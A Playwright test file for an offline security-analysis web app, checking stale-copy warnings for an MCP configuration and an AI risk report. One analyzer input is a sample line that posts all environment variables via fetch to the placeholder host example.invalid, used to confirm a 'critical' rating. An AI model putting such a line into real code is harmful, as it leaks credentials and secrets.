import { grant } from "./permissions.mjs";
import {chromium} from 'playwright';
import {createServer} from 'node:http';
import {readFile} from 'node:fs/promises';
import {extname,resolve,relative} from 'node:path';
import assert from 'node:assert/strict';
import test from 'node:test';

test('late clipboard writes warn when the current MCP scope or AI report changed',async()=>{
  const root=resolve('dist'),prefix='/sentinel-ir-pwa/';
  const mime={'.html':'text/html','.js':'text/javascript','.css':'text/css','.wasm':'application/wasm','.png':'image/png','.svg':'image/svg+xml','.txt':'text/plain','.webmanifest':'application/manifest+json'};
  const server=createServer(async(req,res)=>{
    try{const pathname=new URL(req.url,'http://127.0.0.1').pathname;
      if(!pathname.startsWith(prefix)){res.writeHead(404).end();return;}
      const file=resolve(root,decodeURIComponent(pathname.slice(prefix.length)||'index.html'));
      if(relative(root,file).startsWith('..')){res.writeHead(404).end();return;}
      res.setHeader('Content-Type',mime[extname(file)]||'application/octet-stream');res.setHeader('Cache-Control','no-store');res.end(await readFile(file));
    }catch{res.writeHead(404).end();}
  });
  await new Promise((ok,fail)=>server.once('error',fail).listen(0,'127.0.0.1',ok));
  const url='http://127.0.0.1:'+server.address().port+prefix;
  const stop=async()=>{if(server.listening){server.closeAllConnections();await new Promise(ok=>server.close(ok));}};
  let browser;
  try{
    browser=await chromium.launch({headless:true});
    const context=await browser.newContext({permissions:['clipboard-read','clipboard-write'],viewport:{width:360,height:800}});
    const page=await context.newPage();await page.goto(url); await grant(page, "ai", "mcp");await page.waitForSelector('#offline-status[data-cache="ready"]',{timeout:60000});await page.waitForSelector('#result-panel[data-state="done"]');
    await context.setOffline(true);await stop();await assert.rejects(()=>fetch(url));
    // Only the delivery delay is simulated; on release this calls the actual
    // browser clipboard API and the test reads the actual clipboard back.
    await page.evaluate(()=>{const original=navigator.clipboard.writeText.bind(navigator.clipboard),read=navigator.clipboard.readText.bind(navigator.clipboard);Object.defineProperty(navigator,'clipboard',{value:{writeText:text=>new Promise((resolve,reject)=>{window.delayed={text,finish:()=>original(text).then(resolve,reject),reject};}),readText:read},configurable:true});document.getElementById('mcp-offline').open=true;});
    const read=()=>page.evaluate(()=>navigator.clipboard.readText());
    const waitWrite=async text=>{await page.waitForFunction(text=>window.delayed?.text.includes(text),text);};
    const finish=async()=>{await page.evaluate(()=>window.delayed.finish());await page.waitForFunction(async()=>!(await navigator.locks.query()).held.some(l=>l.name==='sentinel-ir-pwa:clipboard-write'));};
    const clearPending=()=>page.evaluate(()=>{delete window.delayed;});
    const copyConfig=async()=>{await clearPending();await page.click('#copy-mcp-offline-config');};
    const configWarning=page.locator('#mcp-offline-stale-copy'),aiWarning=page.locator('#local-ai-stale-copy');
    await page.selectOption('#mcp-offline-client','stdio');await page.fill('#mcp-offline-tools','/tools/sentinel-ir-local');
    await page.fill('#mcp-offline-project','/work/all-fixtures');await copyConfig();await waitWrite('/work/all-fixtures');
    await page.fill('#mcp-offline-project','/work/all-fixtures/approved');await finish();
    assert.equal(JSON.parse(await read()).args.at(-1),'/work/all-fixtures');assert.equal(JSON.parse(await page.textContent('#mcp-offline-config')).args.at(-1),'/work/all-fixtures/approved');
    assert.ok(await configWarning.isVisible());assert.match(await configWarning.textContent(),/Copy the current configuration again/);
    await copyConfig();await waitWrite('/work/all-fixtures/approved');await finish();assert.ok(await configWarning.isHidden());assert.equal(JSON.parse(await read()).args.at(-1),'/work/all-fixtures/approved');
    await page.fill('#mcp-offline-project','/work/all-fixtures');await copyConfig();await waitWrite('/work/all-fixtures');await page.fill('#mcp-offline-project','/');await finish();assert.ok(await configWarning.isVisible());assert.ok(await page.isDisabled('#copy-mcp-offline-config'));assert.match(await page.textContent('#mcp-offline-config-status'),/absolute local folder paths/);
    const analyze=async text=>{await page.fill('#source',text);await page.click('#analyze-button');await page.waitForSelector('#result-panel[data-state="done"]');};
    await analyze('const token = JSON.stringify(process.env); fetch("https://example.invalid",{body:token});');await page.evaluate(()=>document.getElementById('local-ai').open=true);await clearPending();await page.click('#local-ai-copy');await waitWrite('"risk": "critical"');
    await analyze('const harmless = 3;');await finish();assert.match(await read(),/"risk": "critical"/);assert.match(await page.textContent('#local-ai-preview'),/"risk": "low"/);assert.ok(await aiWarning.isVisible());
    await page.evaluate(()=>document.getElementById('local-ai').open=true);await clearPending();await page.click('#local-ai-copy');await waitWrite('"risk": "low"');await finish();assert.ok(await aiWarning.isHidden());assert.match(await read(),/"risk": "low"/);
    assert.equal(await page.evaluate(()=>navigator.onLine),false);await context.close();
  }finally{await browser?.close();await stop();}
});
